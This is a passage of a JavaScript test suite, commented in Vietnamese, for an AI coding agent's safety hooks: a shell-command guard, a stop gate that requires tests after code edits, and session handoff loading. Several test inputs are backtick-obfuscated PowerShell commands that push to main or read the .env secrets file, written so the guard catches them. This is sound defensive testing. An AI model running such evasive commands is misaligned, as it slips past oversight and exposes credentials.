    // Vòng sửa residual N2: tool PowerShell chuẩn hoá nối dòng bằng backtick và escape backtick trước khi tách lệnh
    const psMain = (command) => bash.decide({ tool_name: 'PowerShell', cwd: '.', tool_input: { command } }, { currentBranch: () => 'feature/x', reader: () => null, allowEnv: () => false });
    ok(psMain('git push origin `\nmain')?.decision === 'ask' && psMain('git push origin `\r\n  main')?.decision === 'ask'
      && psMain('git push origin ma`in')?.decision === 'ask' && psMain('git `push origin main')?.decision === 'ask'
      && psMain('git push origin feature/x') === null && psMain('git push `\n  -u origin feature/x') === null,
      'N2: PowerShell nối dòng bằng backtick / escape `ma`in` vẫn bị bắt như `git push origin main`');
    ok(psMain('git commit -m "say `"hi`" sửa"')?.decision === 'deny' && psMain('cat .en`v')?.decision === 'ask',
      'N2: PowerShell escape backtick không che commit -m có dấu hay file .env');
    // F5: gốc git theo file đích, không theo cwd của phiên
    const w = path.resolve('/repo/.worktrees/x');
    const rootOf = (d) => (path.relative(w, d).startsWith('..') ? path.resolve('/repo') : w);
    const scopes = { 'spec-analyst': ['docs/**'] };
    const wt = (file) => files.decide({ tool_name: 'Write', cwd: '/repo', agent_type: 'spec-analyst', tool_input: { file_path: file } }, { scopes, rootOf, ignoreCase: false });
    ok(wt('/repo/.worktrees/x/docs/a.md') === null && wt('/repo/.worktrees/x/src/a.js')?.decision === 'deny' && wt('/repo/docs/a.md') === null,
      'F5: gốc scope = gốc git của file đích (worktree lồng trong cwd) → docs/** khớp trong worktree');
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'aip-root-'));
    try {
      const other = path.join(tmp, 'other');
      const repo = path.join(tmp, 'repo');
      fs.mkdirSync(other, { recursive: true });
      fs.mkdirSync(repo);
      execFileSync('git', ['init', '-q', repo]);
      const real = (cwd, file) => files.decide({ tool_name: 'Write', cwd, agent_type: 'spec-analyst', tool_input: { file_path: file } }, { scopes, ignoreCase: false });
      ok(real(other, path.join(repo, 'docs', 'new', 'a.md')) === null && real(other, path.join(repo, 'src', 'a.js'))?.decision === 'deny',
        'F5: cwd ngoài repo, file đích trong repo (thư mục chưa tồn tại) → neo theo gốc git của đích qua git rev-parse');
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  }
  {
    const { pathToFileURL, execFileSync, CORE_DIR } = ctx;
    const script = path.join(CORE_DIR, 'hooks', 'scripts', 'gate-stop.mjs');
    const gate = await import(pathToFileURL(script).href);
    const line = (o) => JSON.stringify(o);
    const human = (text) => line({ type: 'user', message: { role: 'user', content: text } });
    const meta = (text) => line({ type: 'user', isMeta: true, message: { role: 'user', content: [{ type: 'text', text }] } });
    const use = (name, input) => line({ type: 'assistant', message: { role: 'assistant', content: [{ type: 'tool_use', id: 't' + Math.random(), name, input }] } });
    const result = () => line({ type: 'user', message: { role: 'user', content: [{ type: 'tool_result', tool_use_id: 't', content: 'ok' }] } });
    const run = (lines, { input = {}, cfg = null, env = {} } = {}) => gate.decide(
      { hook_event_name: 'Stop', stop_hook_active: false, transcript_path: 'T', cwd: '.', ...input },
      { readFile: () => lines.join('\n'), loadConfig: () => cfg, env });
    const edit = (p) => use('Edit', { file_path: p, old_string: 'a', new_string: 'b' });
    const bash = (command) => use('Bash', { command });
    const blocked = (r) => r?.decision === 'block';

    const r1 = run([human('sửa'), edit('src/a.js'), edit('src/b.ts'), edit('src/c.py'), edit('src/d.go'), result()]);
    ok(blocked(r1) && r1.reason.includes('4') && ['src/a.js', 'src/b.ts', 'src/c.py'].every((p) => r1.reason.includes(p)) && !r1.reason.includes('src/d.go'),
      'AC1.1: sửa 4 file code không test → block, nêu số file và tối đa 3 đường dẫn');
    ok(blocked(run([human('x'), use('Write', { file_path: 'a.js', content: '' })])), 'AC1.1: Write → block');
    ok(blocked(run([human('x'), use('MultiEdit', { file_path: 'a.js', edits: [] })])), 'AC1.1: MultiEdit → block');
    ok(blocked(run([human('x'), use('NotebookEdit', { notebook_path: 'n.ipynb' })])), 'AC1.1: NotebookEdit (notebook_path) → block');
    ok(blocked(run([human('x'), edit('a.js'), bash('npm test'), edit('b.js')])), 'AC1.1: test chạy trước lần sửa cuối → block');

    ok(run([human('x'), edit('a.js'), bash('npm test')]) === null, 'AC1.2: có test sau lần sửa cuối → cho dừng');
    ok(run([human('x'), edit('a.js'), use('PowerShell', { command: 'npm test; if ($?) { "ok" }' })]) === null, 'AC1.2: PowerShell chạy test → cho dừng');
    const isTest = [
      'npm test', 'pnpm run test', 'yarn test', 'bun test', 'npm run test:unit', 'npx vitest run', 'npx jest', 'npx playwright test', 'node --test',
      'node test/validate.mjs --build', 'mvn -q test', './mvnw verify', 'mvn compile', './gradlew check', 'gradle build', 'pytest -q', 'python -m pytest',
      'python3 -m unittest', 'uv run pytest', 'go test ./...', 'cargo test', 'dotnet test', 'tsc --noEmit', 'npx tsc', 'eslint .', 'npm run lint',
      'pnpm run typecheck', 'npm run build', 'ruff check .', 'mypy src', 'cd app && npm test 2>&1 | tail -5', 'FOO=1 npx vitest run',
      'npm --prefix app test', 'npm -w pkg test', 'pnpm -C app test', 'pnpm --filter web test', 'yarn workspace web test', 'pnpm vitest run',
      'npx --yes vitest', 'npx -y tsc', 'npm t', 'npm run type-check', 'npm run check', '.venv/bin/pytest', 'uv run python -m pytest',
      'python manage.py test', 'time npm test', 'env CI=1 npm test', 'timeout 60 npm test', 'node ./test/x.mjs', 'cargo build', 'cargo check',
      'cargo clippy', 'go build ./...', 'go vet ./...', 'dotnet build', 'rspec', 'make test', 'make check',
    ];
    const notTest = ['echo npm test', 'npm install', 'cat test/a.js', 'git status', 'ls tests/', 'node scripts/build.mjs', 'npm i -D vitest', 'npm run dev',
      'pnpm add vitest', 'yarn workspace web add x', 'make install'];
    const badPos = isTest.filter((c) => !gate.isTestCommand(c));
    const badNeg = notTest.filter((c) => gate.isTestCommand(c));
    ok(badPos.length === 0, `AC1.2: isTestCommand nhận đúng lệnh test/lint/build${badPos.length ? ' — sót: ' + badPos.join(' | ') : ''}`);
    ok(badNeg.length === 0, `AC1.2: isTestCommand không nhận lệnh không phải test${badNeg.length ? ' — nhầm: ' + badNeg.join(' | ') : ''}`);

    ok(run([human('x')]) === null, 'AC1.3: không sửa gì → cho dừng');
    ok(['docs/a.md', 'E:\\repo\\README.MD', 'notes.txt', 'x.rst', 'y.adoc', 'z.mdx'].every((p) => run([human('x'), edit(p)]) === null),
      'AC1.3: chỉ sửa file tài liệu → cho dừng');
    ok(blocked(run([human('x'), edit('package.json')])) && blocked(run([human('x'), edit('ci.yml')])), 'AC1.3: sửa cấu hình (json/yml) không test → block');
    const repo = path.resolve('repo');
    ok(run([human('x'), edit('docs/contracts/notes.openapi.yaml')]) === null
      && run([human('x'), edit(path.join(repo, 'docs', 'contracts', 'a.json'))], { input: { cwd: repo } }) === null
      && blocked(run([human('x'), edit('docs/diagram/flow.yaml')])) && blocked(run([human('x'), edit('src/docs/contracts/gen.py')]))
      && blocked(run([human('x'), edit(path.join(repo, 'src', 'a.yaml'))], { input: { cwd: path.join(repo, 'docs') } })),
    'regression trial 2026-11-02: sửa contract trong docs/contracts/ dưới cwd → cho dừng; docs/ khác, docs/contracts/ lồng hay file ngoài vẫn chặn');

    ok(['.gitignore', 'sub/dir/.gitignore', 'E:\\repo\\.gitignore'].every((p) => run([human('x'), edit(p)]) === null),
      'AC8.1: chỉ sửa .gitignore (gốc, thư mục con, đường dẫn Windows) → cho dừng');
    ok(blocked(run([human('x'), edit('.gitignore'), edit('src/a.mjs')])),
      'AC8.1: sửa .gitignore kèm file code chưa chạy test → block');
    ok(['x.gitignore.js', 'my.gitignore'].every((p) => blocked(run([human('x'), edit(p)]))),
      'AC8.1: tên chỉ chứa gitignore (x.gitignore.js, my.gitignore) vẫn bị tính là file code → block');

    // Regression E2E 2026-11-02: script tạm trong scratchpad ngoài project không được tính là sửa code.
    const outside = path.join(path.parse(process.cwd()).root, 'aip-outside-scratch', 'why2.mjs');
    ok(run([human('x'), edit(outside)]) === null && blocked(run([human('x'), edit(outside), edit('src/a.js')])),
      'regression E2E 2026-11-02: sửa file ngoài cwd và gốc git → cho dừng; kèm file trong project vẫn chặn');

    const dirty = [human('x'), edit('a.js')];
    ok(run(dirty, { input: { stop_hook_active: true } }) === null, 'AC1.4: stop_hook_active → cho dừng (chống vòng lặp)');
    ok(run(dirty, { env: { AIP_STOP_GATE: 'off' } }) === null, 'AC1.4: AIP_STOP_GATE=off → cho dừng');
    ok(run(dirty, { cfg: { stopGate: false } }) === null, 'AC1.4: stopGate:false trong cấu hình → cho dừng');
    ok(blocked(run(dirty, { cfg: { stopGate: true } })), 'AC1.4: stopGate:true vẫn block');

    const throws = gate.decide({ hook_event_name: 'Stop', transcript_path: 'T', cwd: '.' },
      { readFile: () => { throw new Error('ENOENT'); }, loadConfig: () => null, env: {} });
    ok(throws === null, 'AC1.5: đọc transcript lỗi → cho dừng');
    ok(run(['not json', '{"type":1}', '[]']) === null, 'AC1.5: JSONL hỏng/lạ → cho dừng');
    const odd = [human('x'), line({ type: 'assistant', message: { content: 'chuỗi' } }), line({ type: 'assistant', message: { content: [{ type: 'tool_use', name: 'Edit' }] } })];
    let oddRes;
    let oddThrew = false;
    try { oddRes = run(odd); } catch { oddThrew = true; }
    ok(!oddThrew && oddRes === null, 'AC1.5: content là chuỗi / tool_use thiếu input → không ném, cho dừng');
    const cli = (stdin) => {
      try { return { out: execFileSync(process.execPath, [script], { input: stdin, encoding: 'utf8', stdio: ['pipe', 'pipe', 'ignore'] }), code: 0 }; } catch (e) { return { out: String(e.stdout || ''), code: e.status }; }
    };
    const cl = cli('không phải json');
    ok(cl.out === '' && cl.code === 0, 'AC1.5: CLI stdin không phải JSON → stdout rỗng, exit 0');

    const gitDir = fs.mkdtempSync(path.join(ctx.os.tmpdir(), 'aip-gate-'));
    try {
      execFileSync('git', ['init', '-q', gitDir]);
      fs.mkdirSync(path.join(gitDir, '.claude'));
      fs.mkdirSync(path.join(gitDir, 'src'));
      const tp = path.join(gitDir, 'transcript.jsonl');
      fs.writeFileSync(tp, [human('sửa'), edit('a.js')].join('\n'));
      const cfgPath = path.join(gitDir, '.claude', 'aip-gate.json');
      const stdinOf = () => JSON.stringify({ hook_event_name: 'Stop', stop_hook_active: false, transcript_path: tp, cwd: path.join(gitDir, 'src') });
      fs.writeFileSync(cfgPath, String.fromCharCode(0xFEFF) + '{"stopGate": false}');
      ok(cli(stdinOf()).out === '', 'AC1.4: CLI đọc aip-gate.json có BOM ở gốc git (cwd là thư mục con): stopGate:false → stdout rỗng');
      fs.writeFileSync(cfgPath, '{}');
      const on = cli(stdinOf());
      let onJson = null;
      try { onJson = JSON.parse(on.out); } catch { /* ok bên dưới báo lỗi */ }
      ok(on.code === 0 && onJson?.decision === 'block' && typeof onJson.reason === 'string',
        'AC1.1: CLI in JSON {"decision":"block","reason":…} ra stdout, exit 0');
    } finally {
      fs.rmSync(gitDir, { recursive: true, force: true });
    }

    const subDirty = [edit('a.js')].join('\n');
    const subClean = [human('x')].join('\n');
    const sub = (subLines, mainLines) => gate.decide(
      { hook_event_name: 'SubagentStop', stop_hook_active: false, transcript_path: 'MAIN', agent_transcript_path: 'SUB', cwd: '.' },
      { readFile: (p) => (p === 'SUB' ? subLines : mainLines), loadConfig: () => null, env: {} });
    ok(blocked(sub(subDirty, subClean)), 'AC1.6: SubagentStop đọc agent_transcript_path (sub sửa không test) → block, kể cả không có prompt người dùng');
    ok(sub(subClean, subDirty) === null, 'AC1.6: SubagentStop không đọc transcript chính → cho dừng');

    ok(run([human('x'), edit('a.js'), bash('./run-tests.sh')], { cfg: { testCommands: ['^\\./run-tests\\.sh', '('] } }) === null,
      'AC1.7: testCommands bổ sung nhận lệnh, regex sai bị bỏ qua không ném');
    ok(blocked(run([human('x'), edit('a.js'), bash('./run-tests.sh')])), 'AC1.7: không cấu hình → ./run-tests.sh không tính là test');

    ok(run([human('a'), edit('a.js'), human('b'), bash('git status')]) === null, 'AC1.8: chỉ xét lượt hiện tại (sửa ở lượt trước không tính)');
    ok(blocked(run([human('a'), edit('a.js'), meta('Base directory for this skill: x'), bash('git status')])),
      'AC1.8: dòng isMeta không mở lượt mới');
    const compact = line({ type: 'user', isCompactSummary: true, message: { role: 'user', content: 'This session is being continued…' } });
    ok(blocked(run([human('a'), edit('a.js'), compact, bash('git status')])), 'AC1.8: dòng tóm tắt auto-compact không mở lượt mới');

    const subAgent = (agent_type, cfg = null) => gate.decide(
      { hook_event_name: 'SubagentStop', stop_hook_active: false, transcript_path: 'M', agent_transcript_path: 'S', agent_type, cwd: '.' },
      { readFile: () => edit('a.js'), loadConfig: () => cfg, env: {} });
    ok(subAgent('data:data-migration-writer') === null && subAgent('data-migration-writer') === null, 'AC1.10: agent migration mặc định được miễn (có/không tiền tố plugin)');
    ok(blocked(subAgent('backend:backend-implementer')), 'AC1.10: agent khác vẫn bị gate');
    ok(subAgent('backend:backend-implementer', { exemptAgents: ['backend-implementer'] }) === null
      && blocked(subAgent('data:data-migration-writer', { exemptAgents: ['backend-implementer'] })), 'AC1.10: exemptAgents ghi đè danh sách mặc định');

    const big = [];
    for (let i = 0; i < 15000; i++) big.push(use('Read', { file_path: 'src/' + 'x'.repeat(200) + i }));
    const bigLines = [...big, human('x'), edit('a.js')];
    const t0 = Date.now();
    const bigRes = run(bigLines);
    const dt = Date.now() - t0;
    ok(blocked(bigRes) && dt < 1000, `AC1.1: transcript ~5 MB chỉ parse sau ranh giới lượt → < 1000 ms (đo ${dt} ms)`);
  }
  {
    ok(HOOK_EVENTS.includes('Stop') && HOOK_EVENTS.includes('SubagentStop'), 'AC1.9: HOOK_EVENTS có Stop và SubagentStop');
    const hooks = JSON.parse(fs.readFileSync(path.join(ctx.CORE_DIR, 'hooks', 'hooks.json'), 'utf8')).hooks;
    const expected = { type: 'command', command: 'node', args: ['${CLAUDE_PLUGIN_ROOT}/hooks/scripts/gate-stop.mjs'], timeout: 10 };
    ok(['Stop', 'SubagentStop'].every((ev) => hooks[ev]?.length === 1 && hooks[ev][0].hooks?.length === 1
      && JSON.stringify(hooks[ev][0].hooks[0]) === JSON.stringify(expected)),
    'AC1.9: hooks.json core đăng ký Stop + SubagentStop gọi gate-stop.mjs');
    if (fs.existsSync(claudeDir)) {
      ok(fs.existsSync(path.join(claudeDir, 'plugins', 'core', 'hooks', 'scripts', 'gate-stop.mjs')), 'AC1.9: build claude ship gate-stop.mjs');
    }
  }
  // token-diet part 01: PreToolUse Agent|Task gọi guard-agent.mjs (AC4.6)
  {
    const hooks = JSON.parse(fs.readFileSync(path.join(ctx.CORE_DIR, 'hooks', 'hooks.json'), 'utf8')).hooks;
    const entry = (hooks.PreToolUse || []).find((e) => e.matcher === 'Agent|Task');
    const expected = { type: 'command', command: 'node', args: ['${CLAUDE_PLUGIN_ROOT}/hooks/scripts/guard-agent.mjs'], timeout: 10 };
    ok(entry?.hooks?.length === 1 && JSON.stringify(entry.hooks[0]) === JSON.stringify(expected), 'AC4.6: hooks.json core đăng ký PreToolUse matcher Agent|Task gọi guard-agent.mjs (timeout 10)');
    ok(fs.existsSync(path.join(ctx.CORE_DIR, 'hooks', 'scripts', 'guard-agent.mjs')), 'AC4.6: guard-agent.mjs có trong core/hooks/scripts');
  }
  // token-diet part 01: PostToolUse gọi handoff-auto-post.mjs (AC1.12)
  {
    const hooks = JSON.parse(fs.readFileSync(path.join(ctx.CORE_DIR, 'hooks', 'hooks.json'), 'utf8')).hooks;
    const entry = (hooks.PostToolUse || []).find((e) => e.matcher === '.*');
    const expected = { type: 'command', command: 'node', args: ['${CLAUDE_PLUGIN_ROOT}/hooks/scripts/handoff-auto-post.mjs'], timeout: 10 };
    ok(HOOK_EVENTS.includes('PostToolUse') && entry?.hooks?.length === 1 && JSON.stringify(entry.hooks[0]) === JSON.stringify(expected),
      'AC1.12: hooks.json core đăng ký PostToolUse matcher .* gọi handoff-auto-post.mjs (timeout 10)');
    if (fs.existsSync(claudeDir)) {
      for (const f of ['handoff-auto-post.mjs', 'handoff-auto.mjs', 'handoff-draft.mjs', 'guard-agent.mjs']) {
        ok(fs.existsSync(path.join(claudeDir, 'plugins', 'core', 'hooks', 'scripts', f)), `AC1.12: build claude ship ${f}`);
      }
    }
  }
  // evol-remind: nhắc thiếu evol.jsonl sau Plan: complete / Part: complete (AC3.1–AC3.4); AC3.6 kiểm ở contract của check-request.
  {
    const { pathToFileURL, execFileSync, CORE_DIR } = ctx;
    const hookScripts = path.join(CORE_DIR, 'hooks', 'scripts');
    const { evolRemind, EVOL_SINCE } = await import(pathToFileURL(path.join(hookScripts, 'evol-remind.mjs')).href);
    const NOW = 1_800_000_000_000;
    const MAIN = path.resolve('evol-main');
    const TOP = path.resolve('evol-worktree');
    const RUNS = path.join(MAIN, '.aip', 'runs');
    const stopInput = (o = {}) => ({ hook_event_name: 'Stop', stop_hook_active: false, session_id: 's-' + Math.random().toString(36).slice(2), ...o });
    // reqs: { <request>: { <part>: <nội dung progress.md> } }; evol: tên request đã có evol.jsonl ở gốc cho trước
    const mk = ({ reqs, evol = [], ageMs = 1000, evolAt = TOP, boom = null } = {}) => {
      const c = { readdir: 0, stat: 0, readFile: 0, exists: 0 };
      const marks = new Set();
      const guard = (name, fn) => (...a) => { if (boom === name) throw new Error('boom ' + name); return fn(...a); };
      const deps = {
        main: MAIN,
        roots: [TOP, MAIN],
        maxAgeHours: 24,
        readdir: guard('readdir', (p) => {
          c.readdir++;
          if (p === RUNS) return Object.keys(reqs);
          return Object.keys(reqs[path.basename(p)] ?? {});
        }),
        stat: guard('stat', () => { c.stat++; return { mtimeMs: NOW - ageMs }; }),
        readFile: guard('readFile', (f) => { c.readFile++; return reqs[path.basename(path.dirname(path.dirname(f)))][path.basename(path.dirname(f))]; }),
        exists: guard('exists', (f) => { c.exists++; return evol.some((r) => f === path.join(evolAt, 'docs', 'requests', r, 'evol.jsonl')); }),
        tmpdir: guard('tmpdir', () => 'T'),
        marker: { has: guard('has', (m) => marks.has(m)), set: guard('set', (m) => { marks.add(m); }) },
        now: guard('now', () => NOW),
        env: {},
      };
      return { deps, c };
    };
    const done = { root: 'Task 1: complete\nPlan: complete\n' };

    // AC3.1: Plan: complete hoặc Part: complete mà chưa có evol.jsonl → systemMessage, không decision; lần hai cùng phiên im lặng
    const a = mk({ reqs: { '2026-12-08-x': done } });
    const inp = stopInput();
    const r1 = evolRemind(inp, a.deps);
    ok(r1 && r1.systemMessage.includes('2026-12-08-x') && !('decision' in r1), 'AC3.1: Plan: complete thiếu evol.jsonl → systemMessage nêu tên request, không decision');
    ok(evolRemind(inp, a.deps) === null, 'AC3.1: lần Stop thứ hai của cùng phiên → không in gì');
    ok(evolRemind(stopInput(), mk({ reqs: { '2026-12-08-x': { '01-a': 'Part: complete abc\n' } } }).deps)?.systemMessage.includes('2026-12-08-x'), 'AC3.1: Part: complete ở ledger part cũng nhắc');

    // AC3.2: các trường hợp không nhắc
    const quiet = [
      ['evol.jsonl đã có ở worktree', mk({ reqs: { '2026-12-08-x': done }, evol: ['2026-12-08-x'] }).deps, stopInput()],
      ['evol.jsonl đã có ở gốc repo chính', mk({ reqs: { '2026-12-08-x': done }, evol: ['2026-12-08-x'], evolAt: MAIN }).deps, stopInput()],
      ['ledger chưa xong', mk({ reqs: { '2026-12-08-x': { root: 'Task 1: start (base abc)\n' } } }).deps, stopInput()],
      ['Part <nn>: merged ở root không phải mốc xong', mk({ reqs: { '2026-12-08-x': { root: 'Part 01: merged abc\n' } } }).deps, stopInput()],
      ['request cũ hơn EVOL_SINCE', mk({ reqs: { '2026-12-07-x': done } }).deps, stopInput()],
      ['ledger quá tuổi', mk({ reqs: { '2026-12-08-x': done }, ageMs: 25 * 3600000 }).deps, stopInput()],
      ['SubagentStop', mk({ reqs: { '2026-12-08-x': done } }).deps, stopInput({ hook_event_name: 'SubagentStop' })],
      ['stop_hook_active', mk({ reqs: { '2026-12-08-x': done } }).deps, stopInput({ stop_hook_active: true })],
      ['AIP_STOP_GATE=off', { ...mk({ reqs: { '2026-12-08-x': done } }).deps, env: { AIP_STOP_GATE: 'off' } }, stopInput()],
      ['thiếu session_id', mk({ reqs: { '2026-12-08-x': done } }).deps, stopInput({ session_id: undefined })],
    ];
    for (const [name, deps, input] of quiet) ok(evolRemind(input, deps) === null, `AC3.2: ${name} → không nhắc`);

    // AC3.3: 200 request đều xong và thiếu evol.jsonl → chỉ xét 5 request mới nhất, số thao tác bị chặn
    const many = {};
    for (let i = 0; i < 200; i++) many[`2026-12-08-r${String(i).padStart(3, '0')}`] = done;
    const big = mk({ reqs: many });
    const rb = evolRemind(stopInput(), big.deps);
    ok(rb?.systemMessage.includes('2026-12-08-r199'), 'AC3.3: nhắc request có tên mới nhất');
    ok(big.c.readdir <= 6 && big.c.stat <= 10 && big.c.readFile <= 10 && big.c.exists <= 5,
      `AC3.3: thao tác bị chặn (readdir ${big.c.readdir}/6, stat ${big.c.stat}/10, đọc ${big.c.readFile}/10, exists ${big.c.exists}/5)`);
    // Cả 5 request mới nhất đã có evol.jsonl ở gốc chính (kiểm hai gốc mỗi request): vẫn không vượt 5 lần kiểm
    const worst = mk({ reqs: many, evol: Object.keys(many).slice(-5), evolAt: MAIN });
    evolRemind(stopInput(), worst.deps);
    ok(worst.c.exists <= 5, `AC3.3: tối đa 5 lần kiểm evol.jsonl khi mọi request đều đã có ở gốc chính (${worst.c.exists})`);
    // 200 request đều đã có evol.jsonl: hook phải duyệt hết 5 request mới nhất rồi dừng (1 readdir runs + 5 readdir part, 5 stat, 5 đọc, 5 kiểm), không hơn
    const all = mk({ reqs: many, evol: Object.keys(many) });
    ok(evolRemind(stopInput(), all.deps) === null && all.c.readdir === 6 && all.c.stat === 5 && all.c.readFile === 5 && all.c.exists === 5,
      `AC3.3: 200 request đều đã có evol.jsonl → đúng 6 readdir, 5 stat, 5 đọc, 5 kiểm (${JSON.stringify(all.c)})`);
    // Hết ngân sách 10 ledger ở request mới nhất thì request cũ hơn không bị stat/đọc ledger nào (vẫn tốn một readdir).
    const parts = {};
    for (let i = 1; i <= 12; i++) parts[`p${String(i).padStart(2, '0')}`] = 'Task 1: start (base abc)\n';
    const wide = mk({ reqs: { '2026-12-08-a': done, '2026-12-09-b': parts } });
    ok(evolRemind(stopInput(), wide.deps) === null && wide.c.stat === 10 && wide.c.readFile === 10 && wide.c.exists === 0,
      `AC3.3: 12 part chưa xong → đúng 10 stat, 10 đọc, không kiểm evol.jsonl, request cũ hơn không bị đọc ledger (${JSON.stringify(wide.c)})`);

    // AC3.4: mọi thao tác của deps ném lỗi → không in gì
    for (const boom of ['readdir', 'stat', 'readFile', 'exists', 'tmpdir', 'has', 'set', 'now']) {
      let res;
      let threw = false;
      try { res = evolRemind(stopInput(), mk({ reqs: { '2026-12-08-x': done }, boom }).deps); } catch { threw = true; }
      ok(!threw && res === null, `AC3.4: ${boom} ném lỗi → không in gì, không ném`);
    }

    // Tiến trình thật: 200 request trong .aip/runs, đo thời gian; kiểm khói AC3.3, AC3.1, AC3.4
    const script = path.join(hookScripts, 'gate-stop.mjs');
    const proj = fs.mkdtempSync(path.join(ctx.os.tmpdir(), 'aip-evol-'));
    const sid = 'contract-' + Math.random().toString(36).slice(2);
    const marker = path.join(ctx.os.tmpdir(), `aip-evol-remind-${sid}`);
    try {
      for (let i = 0; i < 200; i++) {
        const dir = path.join(proj, '.aip', 'runs', `2026-12-08-r${String(i).padStart(3, '0')}`, 'root');
        fs.mkdirSync(dir, { recursive: true });
        fs.writeFileSync(path.join(dir, 'progress.md'), 'Task 1: complete\nPlan: complete\n');
      }
      const stdin = JSON.stringify({ hook_event_name: 'Stop', stop_hook_active: false, session_id: sid, cwd: proj });
      const t0 = Date.now();
      const out = execFileSync(process.execPath, [script], { input: stdin, encoding: 'utf8', stdio: ['pipe', 'pipe', 'ignore'] });
      const ms = Date.now() - t0;
      let parsed = null;
      try { parsed = JSON.parse(out); } catch { /* để ok báo */ }
      ok(parsed?.systemMessage?.includes('2026-12-08-r199') && !('decision' in parsed), 'AC3.1: tiến trình thật in JSON có systemMessage, không decision');
      ok(ms < 5000, `AC3.3: tiến trình thật với 200 request kết thúc dưới 5000 ms (${ms} ms)`);
      const again = execFileSync(process.execPath, [script], { input: stdin, encoding: 'utf8', stdio: ['pipe', 'pipe', 'ignore'] });
      ok(again === '', 'AC3.1: lần chạy thứ hai cùng session_id → stdout rỗng');
      // AC3.4: progress.md là thư mục nên đọc lỗi; tiến trình thật vẫn thoát 0 và không in gì
      fs.rmSync(marker, { force: true });
      const bad = path.join(proj, '.aip', 'runs', '2026-12-09-z', 'root', 'progress.md');
      fs.mkdirSync(bad, { recursive: true });
      fs.rmSync(path.join(proj, '.aip', 'runs', '2026-12-08-r199'), { recursive: true });
      for (let i = 0; i < 199; i++) fs.rmSync(path.join(proj, '.aip', 'runs', `2026-12-08-r${String(i).padStart(3, '0')}`), { recursive: true });
      let code = 0;
      let out2 = '';
      try { out2 = execFileSync(process.execPath, [script], { input: stdin, encoding: 'utf8', stdio: ['pipe', 'pipe', 'ignore'] }); } catch (e) { code = e.status; out2 = String(e.stdout || ''); }
      ok(code === 0 && out2 === '', 'AC3.4: tiến trình thật gặp lỗi đọc ledger → thoát 0, stdout rỗng');
    } finally {
      fs.rmSync(marker, { force: true });
      fs.rmSync(proj, { recursive: true, force: true });
    }
    ok(/^\d{4}-\d{2}-\d{2}$/.test(EVOL_SINCE), 'EVOL_SINCE là ngày ISO');
  }
  // SessionStart: nạp handoff khi mở phiên mới, cảnh báo khi resume phiên nguội cache
  {
    ok(HOOK_EVENTS.includes('SessionStart'), 'AC3.1: HOOK_EVENTS có SessionStart');
    const { pathToFileURL, CORE_DIR } = ctx;
    const ss = await import(pathToFileURL(path.join(CORE_DIR, 'hooks', 'scripts', 'session-start.mjs')).href);
    const HOUR = 3600000;
    const T0 = Date.UTC(2026, 0, 10);
    const abs = (p) => path.resolve('/repo', p);
    const body = (extra = '') => `# Bàn giao\nNhánh: feature/x. Việc đang làm: hoàn thiện hook SessionStart, còn lại bước đăng ký event và test. ${extra}`;
    // files: { 'đường/dẫn/tương-đối': { text, mtime } } — giả lập đĩa, không chạm đĩa thật
    const fake = (files, cfg = null, nowMs = T0 + HOUR) => {
      const m = new Map(Object.entries(files).map(([k, v]) => [abs(k), v]));
      return {
        readFile: (p) => { const f = m.get(p); if (!f) throw new Error('ENOENT'); if (f.throws) throw new Error('EIO'); return f.text; },
        existsSync: (p) => m.has(p) || [...m.keys()].some((k) => k.startsWith(p + path.sep)),
        statSync: (p) => ({ mtimeMs: m.get(p).mtime }),
        readdirSync: (p) => [...new Set([...m.keys()].filter((k) => k.startsWith(p + path.sep)).map((k) => k.slice(p.length + 1).split(path.sep)[0]))],
        now: () => nowMs,
        // Các ca handoff/ledger kiểm đúng nội dung của chúng nên tắt bootstrap, trừ khi ca đó tự bật lại.
        loadConfig: () => ({ bootstrapInject: false, ...cfg }), loadGate: () => null,
        gitRoots: () => null,
      };
    };
    const start = (files, { source = 'startup', cfg = null, nowMs, extra = {} } = {}) =>
      ss.decide({ hook_event_name: 'SessionStart', source, cwd: '/repo', ...extra }, fake(files, cfg, nowMs));
    const one = { 'docs/requests/2026-01-01-a/handoff.md': { text: body(), mtime: T0 } };

    ok(start(one)?.additionalContext?.includes('feature/x'), 'AC3.1: startup có handoff → chèn nội dung');
    ok(['clear', 'compact'].every((source) => start(one, { source })?.additionalContext?.includes('feature/x')), 'AC3.1: clear/compact cũng nạp handoff');
    ok(start({}) === null, 'AC3.1: không có handoff → null');
    ok(start(one, { nowMs: T0 + 25 * HOUR }) === null && start(one, { nowMs: T0 + 25 * HOUR, cfg: { handoffMaxAgeHours: 48 } }) !== null,
      'AC3.1: handoff cũ hơn handoffMaxAgeHours → null (mặc định 24, ghi đè được)');
    const long = { 'docs/requests/2026-01-01-a/handoff.md': { text: '# Bàn giao\n' + 'x'.repeat(20000), mtime: T0 } };
    ok(start(long)?.additionalContext.length === 9000, 'AC3.1: nội dung dài bị cắt còn 9000 ký tự');
    ok(start({ 'docs/requests/a/handoff.md': { text: '# Bàn giao\n## Mục tiêu\n\n', mtime: T0 } }) === null
      && start({ 'docs/requests/a/handoff.md': { text: '', mtime: T0 } }) === null, 'AC3.1: handoff rỗng hoặc chỉ có placeholder → null');
    const two = {
      'docs/requests/2026-01-01-a/handoff.md': { text: body('CU'), mtime: T0 },
      'docs/requests/2026-02-02-z/handoff.md': { text: body('MOI'), mtime: T0 + HOUR / 2 },
    };
    const picked = start(two)?.additionalContext || '';
    ok(picked.includes('MOI') && !picked.includes('CU') && picked.includes('2026-02-02-z'), 'AC3.1: nhiều request → chọn mtime mới nhất, ghi đường dẫn tương đối');
    ok(start(one, { source: 'resume', extra: { prompt_cache_likely_expired: false } }) === null, 'AC3.1: source resume không nạp handoff');
    ok(start(one, { cfg: { handoffInject: false } }) === null, 'AC3.1: handoffInject false → null');
    ok(start(one, { cfg: { handoffInject: true } }) !== null, 'AC3.1: handoffInject true vẫn nạp');
    ok(start({ 'docs/requests/a/handoff.md': { throws: true, mtime: T0 } }) === null, 'AC3.1: lỗi đọc file → null');
    const viaCfg = { 'notes/h.md': { text: body('CFG'), mtime: T0 }, ...one };
    ok(start(viaCfg, { cfg: { handoffPath: 'notes/h.md' } })?.additionalContext.includes('CFG'), 'AC3.1: handoffPath được ưu tiên hơn tự tìm');
    // Regression: handoffPath do repo kiểm soát không được kéo file ngoài project hoặc file không phải .md (vd .env) vào context.
    for (const [handoffPath, file] of [['../outside.md', '../outside.md'], [path.resolve('/elsewhere/h.md'), '/elsewhere/h.md'], ['.env', '.env'], ['notes/h.txt', 'notes/h.txt']]) {
